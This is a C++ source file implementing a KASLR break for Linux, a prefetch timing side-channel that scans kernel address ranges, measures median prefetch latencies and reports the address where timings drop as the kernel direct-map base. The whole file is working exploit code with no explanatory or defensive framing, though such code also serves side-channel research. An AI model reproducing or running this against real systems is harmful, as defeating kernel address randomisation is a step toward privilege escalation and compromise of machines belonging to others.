#include "kaslr_break.hpp"
#include <stdio.h>
#include <sys/mman.h>
#include <vector>
#include <algorithm>

static void prefetch_warmup(void)
{
    uint8_t *buf; 
    size_t buf_sz = HUGE_PAGE_SZ;
    
    buf = (uint8_t *) mmap(NULL , buf_sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    madvise(buf, buf_sz, MADV_HUGEPAGE);
    if(buf == MAP_FAILED) {
        printf("Cannot allocate warmup buf\n");
        return;
    }

    for(size_t i = 0; i < buf_sz; i++) {
        buf[i] = rand() % 256;
    }

    munmap(buf, buf_sz);
}

static uint64_t address_is_mapped(uint8_t *addr)
{
    #define NR_TESTS 128
    uint64_t times[NR_TESTS];
    for (int i = 0; i < NR_TESTS; i++) {
        cpuid();
        evict_ipc();
        times[i] = time_prefetch(addr);
    }
    
    uint64_t median = median_sort(times, NR_TESTS);
    printf("[+]addr 0x%lx %lu\n", addr, median);

    return median;
}



kva_t kaslr_break(){
    kva_t p;
    std::vector<uint64_t> timings;
    std::vector<kva_t> addrs;

    prefetch_warmup();   
    // for(p = KVA_START; p < KVA_END; p += LINEAR_MAPPING_ALIGN) {
    //     timings.push_back(address_is_mapped((uint8_t *) p));
    //     addrs.push_back(p);
    // }

    for(p = KERNEL_START; p < KERNEL_END; p += LINEAR_KERNEL_ALIGN) {
        timings.push_back(address_is_mapped((uint8_t *) p));
        addrs.push_back(p);
    }

    uint64_t max_diff = 0;
    size_t directmap_idx = 0;
    uint64_t min_time = 1000000000;

    for (size_t i = 1; i < timings.size(); ++i) {
        if (timings[i-1] > timings[i]) {
            uint64_t diff = timings[i-1] - timings[i];
            if (diff > max_diff && timings[i] < min_time) {
                max_diff = diff;
                directmap_idx = i;
            }
        }
        min_time = std::min(min_time, timings[i]);
    }

    if (directmap_idx > 0) {
        printf("[+] Found potential direct-map start based on largest drop.\n");
        printf("[+] Previous time: %lu, Current time: %lu, Drop: %lu\n", timings[directmap_idx-1], timings[directmap_idx], max_diff);
        printf("[+] directmap: 0x%lx\n", addrs[directmap_idx]);
    } else {
        printf("\n[-] Could not find a significant drop to identify direct-map.\n");
    }
    return addrs[directmap_idx];
}


int main(void)
{
    kaslr_break();
    return 0;
}